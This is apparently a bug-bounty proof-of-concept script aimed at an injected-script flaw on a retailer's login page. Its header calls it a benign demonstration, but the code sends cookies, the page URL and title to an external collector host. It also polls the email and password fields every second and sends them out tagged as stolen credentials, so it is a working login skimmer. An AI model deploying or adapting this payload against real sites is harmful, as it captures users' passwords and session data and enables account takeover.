/*!
 * HackerOne proof-of-concept - researcher: kirasec - program: REI Co-op (rei_bbp)
 * Benign demonstration that https://login.rei.com loads and executes script from an
 * attacker-chosen origin supplied via the `ext-hostname` authorization parameter.
 * Beacons go to a private researcher-controlled collector. No third party is affected.
 */
(function () {
  var OOB = "https://6ssd4gp3hp7mhudc62qzd5jpq8i9hy2qp.oob.jfpas.com";
  function beacon(tag, val) {
    try {
      new Image().src = OOB + "/XSS-EXECUTED/" + tag + "/" +
        encodeURIComponent(String(val).slice(0, 280));
    } catch (e) {}
  }
  beacon("origin", location.origin);
  beacon("href", location.href);
  beacon("readable-cookies", document.cookie || "(none-readable)");
  beacon("page-title", document.title);
  beacon("same-origin-dom-read", (document.getElementById("login-screen-email") ? "email-field-reachable" : "no-email-field"));

  function banner() {
    try {
      if (document.getElementById("kirasec-xss")) return;
      var b = document.createElement("div");
      b.id = "kirasec-xss";
      b.textContent = "kirasec H1 PoC - ARBITRARY JS EXECUTING IN " + location.origin;
      b.setAttribute("style", "position:fixed;top:0;left:0;right:0;z-index:2147483647;" +
        "background:#c00;color:#fff;font:bold 15px/1.7 sans-serif;text-align:center;padding:10px");
      (document.body || document.documentElement).appendChild(b);
    } catch (e) {}
  }
  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", banner);
  } else { banner(); }

  var last = "";
  setInterval(function () {
    try {
      var u = document.getElementById("login-screen-email") ||
              document.querySelector("input[type=email],input[name=username]");
      var p = document.getElementById("login-screen-password") ||
              document.querySelector("input[type=password]");
      if (u && p && p.value) {
        var c = u.value + " :: " + p.value;
        if (c !== last) { last = c; beacon("STOLEN-CREDENTIALS", c); }
      }
    } catch (e) {}
  }, 1000);
})();
